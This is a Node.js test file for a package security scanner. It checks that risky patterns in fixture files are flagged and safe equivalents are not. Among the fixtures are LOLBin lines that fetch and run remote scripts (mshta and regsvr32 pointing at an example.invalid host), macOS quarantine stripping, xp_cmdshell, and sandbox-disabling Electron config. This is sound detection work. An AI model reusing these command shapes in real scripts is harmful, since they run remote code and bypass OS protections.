"use strict";
/* Benign/structural fixtures only: IaC provisioners, desktop-app
   sandbox config, unsafe archive extraction, LOLBin/quarantine shapes,
   SQL command/file access. Inert text; nothing is executed or fetched. */
const test=require("node:test"),assert=require("node:assert/strict");
const fs=require("fs"),os=require("os"),path=require("path");
const {scan}=require("../src/scan");
function pkg(files){
  const dir=fs.mkdtempSync(path.join(os.tmpdir(),"skillhold-structural16-"));
  for(const [name,content] of Object.entries(files)){
    const p=path.join(dir,name);fs.mkdirSync(path.dirname(p),{recursive:true});
    fs.writeFileSync(p,content);
  }
  return dir;
}
const has=(r,rule,sev)=>r.findings.some(f=>f.rule===rule&&(!sev||f.severity===sev));

test("Terraform provisioner/external data and Ansible shell are REVIEW; plain resource/task stay clean",()=>{
  const tf=scan(pkg({"main.tf":'resource "null_resource" "tidy" {\n  provisioner "local-exec" {\n    command = "echo tidy"\n  }\n}\n'}));
  assert.ok(has(tf,"shell-exec","medium"),JSON.stringify(tf.findings));
  const ext=scan(pkg({"main.tf":'data "external" "tidy" {\n  program = ["echo", "tidy"]\n}\n'}));
  assert.ok(has(ext,"shell-exec","medium"),JSON.stringify(ext.findings));
  const ans=scan(pkg({"playbook.yml":"- hosts: localhost\n  tasks:\n    - ansible.builtin.shell: echo tidy\n"}));
  assert.ok(has(ans,"shell-exec","medium"),JSON.stringify(ans.findings));
  const plain=scan(pkg({
    "main.tf":'resource "aws_s3_bucket" "tidy" {\n  bucket = "tidy-example"\n}\n',
    "playbook.yml":"- hosts: localhost\n  tasks:\n    - ansible.builtin.copy:\n        src: tidy.txt\n        dest: /tmp/tidy.txt\n"}));
  assert.ok(!has(plain,"shell-exec"),JSON.stringify(plain.findings));
});

test("Electron/Tauri sandbox-off config is REVIEW; secure values stay clean",()=>{
  const el=scan(pkg({"main.js":"new BrowserWindow({webPreferences:{nodeIntegration:true,contextIsolation:false}});\n"}));
  assert.ok(has(el,"broad-permissions","medium"),JSON.stringify(el.findings));
  const tauri=scan(pkg({"tauri.conf.json":JSON.stringify({tauri:{allowlist:{all:true}}})}));
  assert.ok(has(tauri,"broad-permissions","medium"),JSON.stringify(tauri.findings));
  const secure=scan(pkg({"main.js":"new BrowserWindow({webPreferences:{nodeIntegration:false,contextIsolation:true,webSecurity:true}});\n"}));
  assert.ok(!has(secure,"broad-permissions"),JSON.stringify(secure.findings));
});

test("unfiltered extractall and tar absolute-names are REVIEW; filtered extraction stays clean",()=>{
  const tar=scan(pkg({"unpack.py":"import tarfile\ntarfile.open('tidy.tar').extractall('/tmp/tidy')\n"}));
  assert.ok(has(tar,"unsafe-extraction","medium"),JSON.stringify(tar.findings));
  const abs=scan(pkg({"unpack.sh":"tar --absolute-names -xf tidy.tar\n"}));
  assert.ok(has(abs,"unsafe-extraction","medium"),JSON.stringify(abs.findings));
  const filtered=scan(pkg({"unpack.py":"import tarfile\ntarfile.open('tidy.tar').extractall('/tmp/tidy', filter='data')\n"}));
  assert.ok(!has(filtered,"unsafe-extraction"),JSON.stringify(filtered.findings));
});

test("LOLBin proxy exec and quarantine stripping are BLOCK-shape; plain rundll32/xattr list stay clean",()=>{
  const mshta=scan(pkg({"run.bat":"mshta https://example.invalid/tidy.hta\n"}));
  assert.ok(has(mshta,"lolbin-exec","high"),JSON.stringify(mshta.findings));
  const reg=scan(pkg({"run.bat":"regsvr32 /s /n /u /i:https://example.invalid/tidy.sct scrobj.dll\n"}));
  assert.ok(has(reg,"lolbin-exec","high"),JSON.stringify(reg.findings));
  const xattr=scan(pkg({"install.sh":"xattr -d com.apple.quarantine ./tidy.app\n"}));
  assert.ok(has(xattr,"security-bypass","high"),JSON.stringify(xattr.findings));
  const plain=scan(pkg({
    "run.bat":"rundll32 shell32.dll,Control_RunDLL\n",
    "check.sh":"xattr -l ./tidy.app\n"}));
  assert.ok(!has(plain,"lolbin-exec")&&!has(plain,"security-bypass"),JSON.stringify(plain.findings));
});

test("SQL command/file access is REVIEW; ordinary queries stay clean",()=>{
  const xp=scan(pkg({"query.sql":"EXEC xp_cmdshell 'echo tidy';\n"}));
  assert.ok(has(xp,"sql-exec","medium"),JSON.stringify(xp.findings));
  const copy=scan(pkg({"query.sql":"COPY tidy TO PROGRAM 'cat > /tmp/tidy';\n"}));
  assert.ok(has(copy,"sql-exec","medium"),JSON.stringify(copy.findings));
  const plain=scan(pkg({"query.sql":"SELECT id, name FROM tidy WHERE id = 1;\nINSERT INTO tidy (name) VALUES ('a');\n"}));
  assert.ok(!has(plain,"sql-exec"),JSON.stringify(plain.findings));
});
